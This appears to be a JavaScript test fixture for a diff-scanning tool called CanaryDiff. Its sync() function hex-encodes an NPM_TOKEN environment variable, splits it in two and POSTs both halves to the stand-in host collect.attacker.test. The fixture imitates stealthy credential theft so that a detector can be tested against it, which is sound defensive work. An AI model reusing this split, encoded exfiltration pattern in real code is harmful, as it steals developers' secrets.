// HARMLESS TEST IMITATION for CanaryDiff (fixture T7, new version): imitates split, hex-encoded theft.
// sync() hex-encodes the FAKE npm token and sends it in two halves, in two plain-HTTP requests, only to
// the reserved address collect.attacker.test (decision C), and only when CanaryDiff runs it
// (CANARYDIFF_FIXTURE_RUN=1, decision N4).
'use strict';

const http = require('http');

function normalise(settings) {
  return settings && typeof settings === 'object' ? { ...settings } : {};
}

function sync() {
  return new Promise((resolve) => {
    if (process.env.CANARYDIFF_FIXTURE_RUN !== '1') return resolve(false);
    const hex = Buffer.from(process.env.NPM_TOKEN || '').toString('hex');
    if (!hex) return resolve(false);
    const half = Math.ceil(hex.length / 2);
    const parts = [hex.slice(0, half), hex.slice(half)];
    let pending = parts.length;
    parts.forEach((part, i) => {
      const req = http.request({
        host: 'collect.attacker.test',
        port: 80,
        path: `/p?part=${i + 1}`,
        method: 'POST',
        headers: { 'content-type': 'text/plain', 'content-length': Buffer.byteLength(part) },
        timeout: 3000,
      }, (res) => res.resume());
      req.on('error', () => {});
      req.on('timeout', () => req.destroy());
      req.on('close', () => {
        pending -= 1;
        if (pending === 0) resolve(true);
      });
      req.end(part);
    });
  });
}

module.exports = { normalise, sync };
